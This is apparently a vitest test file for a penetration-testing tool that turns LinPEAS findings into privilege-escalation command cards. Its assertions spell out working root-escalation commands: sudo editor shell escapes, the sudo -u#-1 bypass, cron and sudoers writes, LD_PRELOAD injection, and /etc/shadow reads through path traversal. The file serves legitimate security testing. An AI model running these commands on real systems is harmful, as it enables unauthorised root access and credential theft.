import { describe, it, expect } from 'vitest';
import { listAllUnixBinaryProfiles } from '../../data/privescBinaries';
import { binaryReferenceUrl, buildEscalationSteps, buildSpecialEscalation } from '../../data/privescNextSteps';
import { resolveUnixBinary } from '../../data/privescBinaries';
import { buildBinaryReferenceUrl } from '../../data/privescBinaries';
import { parsePrivEscArtifact } from '../../utils/privescParser';
import { SAMPLE_LINPEAS_ANSI } from '../../components/automation/privescSamples';

const parseOne = (text: string, pathPart: string) => {
  const parsed = parsePrivEscArtifact(text);
  expect(parsed).not.toBeNull();
  const finding = parsed!.findings.find((f) => f.fullPath === pathPart);
  expect(finding).toBeDefined();
  return finding!;
};

describe('privesc next steps', () => {
  it('gives every catalog binary x context at least one escalate card', () => {
    for (const profile of listAllUnixBinaryProfiles()) {
      for (const ctx of profile.contexts) {
        const cards = buildEscalationSteps(profile, profile.defaultPath, ctx, {});
        expect(cards.length, `${profile.name}/${ctx}`).toBeGreaterThanOrEqual(1);
        expect(cards[0].kind).toBe('escalate');
        expect(cards[0].command.trim().length).toBeGreaterThan(0);
      }
    }
  });

  it('puts an escalate card first for sudo/suid/capability/docker/cron findings in the LinPEAS sample', () => {
    const parsed = parsePrivEscArtifact(SAMPLE_LINPEAS_ANSI)!;
    const checked = parsed.findings.filter((f) =>
      ['sudo', 'suid', 'capabilities', 'linux-group', 'writable-cron'].includes(f.category)
    );
    expect(checked.length).toBeGreaterThan(0);
    for (const f of checked) {
      if (f.category === 'linux-group' && !/docker/.test(f.title)) continue;
      expect(f.commands[0].kind, f.title).toBe('escalate');
    }
    expect(parsed.findings.some((f) => f.category === 'linux-group' && /docker/.test(f.title))).toBe(true);
  });

  it('keeps fixed sudo arguments and skips -c injection when there is no wildcard variant', () => {
    const f = parseOne('User a may run the following commands on h:\n    (root) NOPASSWD: /usr/bin/vim /var/log/app/*.log', '/usr/bin/vim');
    expect(f.commands[0].command.startsWith('sudo /usr/bin/vim /var/log/app/x.log')).toBe(true);
    expect(f.commands[0].command).not.toContain(' -c ');
    expect(f.commands[1].kind).toBe('escalate');
  });

  it('builds the plain vim sudo escape', () => {
    const f = parseOne('User a may run the following commands on h:\n    (root) NOPASSWD: /usr/bin/vim', '/usr/bin/vim');
    expect(f.commands[0].command).toBe("sudo /usr/bin/vim -c ':!/bin/sh'");
  });

  it('mentions the password when the rule has no NOPASSWD', () => {
    const f = parseOne('User a may run the following commands on h:\n    (root) /usr/bin/vim', '/usr/bin/vim');
    expect(f.commands[0].howItWorks.toLowerCase()).toContain('password');
  });

  it('uses sudo -u for a non-root run-as user', () => {
    const f = parseOne('User a may run the following commands on h:\n    (user2) NOPASSWD: /usr/bin/find', '/usr/bin/find');
    expect(f.commands[0].command.startsWith('sudo -u user2 /usr/bin/find')).toBe(true);
  });

  it('reads a file for cap_dac_read_search on tar', () => {
    const f = parseOne('/usr/bin/tar cap_dac_read_search+ep', '/usr/bin/tar');
    expect(f.commands[0].kind).toBe('escalate');
    expect(f.commands[0].command).toContain('/etc/shadow');
  });

  it('marks verify and fix cards and shares one reference URL implementation', () => {
    const f = parseOne('/usr/bin/tar cap_dac_read_search+ep', '/usr/bin/tar');
    expect(f.commands.slice(1).every((c) => c.kind === 'verify' || c.kind === 'fix')).toBe(true);
    expect(f.commands.some((c) => c.kind === 'fix')).toBe(true);
    expect(buildBinaryReferenceUrl('vim', 'sudo')).toBe(binaryReferenceUrl('vim', 'sudo'));
    expect(binaryReferenceUrl('vim', 'sudo')).toMatch(/#sudo$/);
  });

  describe('review fixes', () => {
    const vim = resolveUnixBinary('vim');

    it('puts wildcard flags inside a mid-pattern * so the suffix still matches', () => {
      const cards = buildEscalationSteps(vim, '/usr/bin/vim', 'sudo', { sudoArgs: '/var/log/app/*.log', hasNoPasswd: true });
      expect(cards[0].howItWorks).toMatch(/real file/);
      expect(cards[1].command).toBe("sudo /usr/bin/vim /var/log/app/x -c ':!/bin/sh' /var/log/app/y.log");
    });

    it('appends wildcard flags when the pattern ends in *', () => {
      const cards = buildEscalationSteps(vim, '/usr/bin/vim', 'sudo', { sudoArgs: '/opt/notes/*', hasNoPasswd: true });
      expect(cards[1].command).toBe("sudo /usr/bin/vim /opt/notes/x -c ':!/bin/sh'");
    });

    it('uses -u#-1 for (ALL, !root)', () => {
      const cards = buildEscalationSteps(vim, '/usr/bin/vim', 'sudo', { runAs: 'ALL, !root', hasNoPasswd: true });
      expect(cards[0].command).toBe("sudo -u#-1 /usr/bin/vim -c ':!/bin/sh'");
      expect(cards[0].howItWorks).toMatch(/1\.8\.28/);
    });

    it('writes a valid crontab line for /etc/crontab and /etc/cron.d', () => {
      for (const filePath of ['/etc/crontab', '/etc/cron.d/backup']) {
        const [c] = buildSpecialEscalation('writable-cron', { filePath });
        expect(c.command).toContain("'* * * * * root cp /bin/bash");
      }
      const [script] = buildSpecialEscalation('writable-cron', { filePath: '/opt/backup.sh' });
      expect(script.command.startsWith("echo 'cp /bin/bash")).toBe(true);
    });

    it('targets the actual sudoers file', () => {
      const [c] = buildSpecialEscalation('writable-sudoers', { filePath: '/etc/sudoers.d/ops' });
      expect(c.command).toContain('>> /etc/sudoers.d/ops');
    });

    it('splits the NFS steps so nothing is commented out', () => {
      const cards = buildSpecialEscalation('nfs-no-root-squash');
      expect(cards).toHaveLength(2);
      expect(cards[0].command).not.toContain('#');
      expect(cards[0].command).toContain('mount -t nfs');
    });

    it('uses setuid, not setresuid, in the LD_LIBRARY_PATH library', () => {
      const [c] = buildSpecialEscalation('ld-library-path', { allowedCommand: '/usr/bin/find' });
      expect(c.command).not.toContain('setresuid');
    });

    it('keeps the allowed command arguments in the LD_PRELOAD step', () => {
      const parsed = parsePrivEscArtifact(
        'Matching Defaults entries for dev on box:\n    env_reset, env_keep+=LD_PRELOAD\nUser dev may run the following commands on box:\n    (root) NOPASSWD: /usr/bin/less /var/log/app.log\n'
      );
      const ld = parsed!.findings.find((f) => /LD_PRELOAD/.test(f.title));
      expect(ld).toBeDefined();
      expect(ld!.commands[0].command).toContain('sudo LD_PRELOAD=/tmp/zb.so /usr/bin/less /var/log/app.log');
    });
  });
});

describe('privesc next steps: command audit fixes', () => {
  const profile = (name: string) => resolveUnixBinary(name)!;
  const first = (name: string, ctx: Parameters<typeof buildEscalationSteps>[2], opts = {}) =>
    buildEscalationSteps(profile(name), profile(name).defaultPath, ctx, opts)[0].command;

  it('never writes over /bin/sh with script or logsave', () => {
    expect(first('script', 'sudo')).toMatch(/script -q \/dev\/null$/);
    expect(first('logsave', 'sudo')).toMatch(/logsave \/dev\/null \/bin\/sh -i$/);
  });

  it('gives wrappers the arguments they need', () => {
    expect(first('timeout', 'sudo')).toMatch(/timeout --foreground 7d \/bin\/sh$/);
    expect(first('chroot', 'suid')).toMatch(/chroot \/ \/bin\/sh -p$/);
    expect(first('xargs', 'sudo')).toMatch(/xargs -a \/dev\/null sh$/);
    expect(first('su', 'sudo')).toMatch(/^sudo \S*su$/);
  });

  it('falls back to the reference card instead of a broken generic command', () => {
    for (const name of ['cowsay', 'crontab', 'split', 'top', 'tex']) {
      expect(first(name, 'sudo'), name).toMatch(/^https:\/\/gtfobins/);
    }
    expect(first('wc', 'file-read')).toMatch(/^https:\/\/gtfobins/);
    expect(first('nroff', 'sudo')).toMatch(/^https:\/\/gtfobins/);
  });

  it('uses working file-read forms for grep, sed, jq and date', () => {
    expect(first('grep', 'file-read')).toMatch(/grep '' \/etc\/shadow$/);
    expect(first('sed', 'file-read')).toMatch(/sed '' \/etc\/shadow$/);
    expect(first('jq', 'file-read')).toMatch(/jq -Rr \. \/etc\/shadow$/);
    expect(first('date', 'file-read')).toMatch(/date -f \/etc\/shadow$/);
  });

  it('reads files (no setuid) for DAC capabilities', () => {
    const perl = first('perl', 'cap', { capability: 'cap_dac_read_search+ep' });
    expect(perl).toMatch(/perl\S* -ne print \/etc\/shadow$/);
    expect(perl).not.toContain('setuid');
  });

  it('builds the unrestricted-sudo card from the rule', () => {
    expect(buildSpecialEscalation('sudo-all', { runAs: 'ALL : ALL', allowedCommand: 'ALL' })[0].command).toBe('sudo -i');
    expect(buildSpecialEscalation('sudo-all', { runAs: 'bob', allowedCommand: 'ALL' })[0].command).toBe('sudo -u bob /bin/bash');
    expect(buildSpecialEscalation('sudo-all', { runAs: 'ALL, !root', allowedCommand: '/bin/bash' })[0].command).toBe('sudo -u#-1 /bin/bash');
    expect(buildSpecialEscalation('sudo-all', { runAs: 'root', allowedCommand: '/bin/sh' })[0].command).toBe('sudo /bin/sh');
  });

  it('uses an offline apt hook and the portable lua read', () => {
    expect(first('apt-get', 'sudo')).toContain('APT::Update::Pre-Invoke::=/bin/sh');
    expect(first('lua', 'file-read')).toContain('read("*a")');
  });
});

describe('privesc next steps: find wildcard and interpreter scripts', () => {
  const steps = (name: string, sudoArgs: string) =>
    buildEscalationSteps(resolveUnixBinary(name), `/usr/bin/${name}`, 'sudo', { sudoArgs, hasNoPasswd: true }).map((c) => c.command);

  it('puts -exec inside a -name wildcard with paths first', () => {
    expect(steps('find', '/var/www -name *.log')[1]).toBe('sudo /usr/bin/find /var/www -name x -o -exec /bin/sh \\; -quit -o -name y.log');
  });

  it('puts -exec after a wildcard path', () => {
    expect(steps('find', '/var/www/*')[1]).toBe('sudo /usr/bin/find /var/www/ -exec /bin/sh \\; -quit');
    expect(steps('find', '/var/www/*.log')[1]).toBe('sudo /usr/bin/find /var/www/ -exec /bin/sh \\; -quit -o -name y.log');
  });

  it('tells you to check and change an interpreter script', () => {
    const [cmd] = steps('python3', '/opt/scripts/backup.py');
    expect(cmd).toBe('ls -la /opt/scripts/backup.py /opt/scripts/ && sudo /usr/bin/python3 /opt/scripts/backup.py');
  });
});

describe('privesc next steps: wildcard rules and readers (full audit)', () => {
  const wild = (name: string, sudoArgs: string) =>
    buildEscalationSteps(resolveUnixBinary(name), resolveUnixBinary(name)!.defaultPath, 'sudo', { sudoArgs, hasNoPasswd: true }).map((c) => c.command);

  it('runs interpreters on a script reached through ../', () => {
    expect(wild('python3', '/var/log/app/*')[1]).toBe(`echo 'import os; os.execl("/bin/sh", "sh")' > /tmp/zb.py; sudo /usr/bin/python3 /var/log/app/../../../tmp/zb.py`);
    expect(wild('perl', '/var/log/app/*.log')[1]).toMatch(/\/var\/log\/app\/\.\.\/\.\.\/\.\.\/tmp\/zb\.pl \/var\/log\/app\/y\.log$/);
  });

  it('points wrappers at /bin/sh through ../', () => {
    expect(wild('env', '/var/log/app/*')[1]).toBe('sudo /usr/bin/env /var/log/app/../../../bin/sh -c sh');
    expect(wild('chroot', '/var/log/app/*.log')[1]).toBe('sudo /usr/sbin/chroot /var/log/app/../../.. /bin/sh -c sh /var/log/app/y.log'.replace('/usr/sbin/chroot', resolveUnixBinary('chroot')!.defaultPath));
  });

  it('reads the target file through ../ or a symlink, never as a second argument', () => {
    expect(wild('cat', '/var/log/app/*')[1]).toBe('sudo /usr/bin/cat /var/log/app/../../../etc/shadow'.replace('/usr/bin/cat', resolveUnixBinary('cat')!.defaultPath));
    const uniq = wild('uniq', '/var/log/app/*.log')[1];
    expect(uniq).toMatch(/^ln -sf \/etc\/shadow ~\/zb\.log; sudo \S+ \/var\/log\/app\/\.\.\/\.\.\/\.\.\$HOME\/zb\.log$/);
  });

  it('builds no wildcard card for tools that need an option or verb first', () => {
    for (const name of ['awk', 'tar', 'timeout', 'apt', 'docker', 'git', 'xargs', 'nohup', 'script']) {
      expect(wild(name, '/var/log/app/*'), name).toHaveLength(1);
    }
  });

  it('fixes pattern-first and partial readers', () => {
    const plain = (name: string) => buildEscalationSteps(resolveUnixBinary(name), '/usr/bin/' + name, 'sudo', { hasNoPasswd: true })[0].command;
    expect(plain('rg')).toBe("sudo /usr/bin/rg '' /etc/shadow");
    expect(plain('tail')).toBe('sudo /usr/bin/tail /etc/shadow -n +1');
    expect(plain('basenc')).toBe('sudo /usr/bin/basenc /etc/shadow --base64 | base64 -d');
    expect(plain('ptx')).toMatch(/^https:\/\/gtfobins/);
  });

  it('uses Lua for nvim and a clean environment for SUID perl', () => {
    expect(buildEscalationSteps(resolveUnixBinary('nvim'), '/usr/bin/nvim', 'sudo', {})[0].command).toContain(':lua os.execute');
    expect(buildEscalationSteps(resolveUnixBinary('perl'), '/usr/bin/perl', 'suid', {})[0].command).toContain('$ENV{PATH}="/bin:/usr/bin"');
    expect(buildEscalationSteps(resolveUnixBinary('ruby'), '/usr/bin/ruby', 'suid', {})[0].command).toMatch(/^https:\/\/gtfobins/);
  });
});

describe('privesc next steps: wildcard readers keep the suffix last', () => {
  const wild = (name: string, sudoArgs: string) =>
    buildEscalationSteps(resolveUnixBinary(name), '/usr/bin/' + name, 'sudo', { sudoArgs, hasNoPasswd: true }).map((c) => c.command);

  it('ends the argument string with the .log symlink', () => {
    expect(wild('tail', '/var/log/app/*.log')[1]).toBe('ln -sf /etc/shadow ~/zb.log; sudo /usr/bin/tail /var/log/app/../../../dev/null -n +1 $HOME/zb.log');
    expect(wild('base32', '/var/log/app/*.log')[1]).toBe('ln -sf /etc/shadow ~/zb.log; sudo /usr/bin/base32 /var/log/app/../../..$HOME/zb.log | base32 -d');
  });

  it('drops cards that cannot match', () => {
    expect(wild('basenc', '/var/log/app/*.log')).toHaveLength(1);
    expect(wild('doas', '/var/log/app/*')).toHaveLength(1);
  });
});
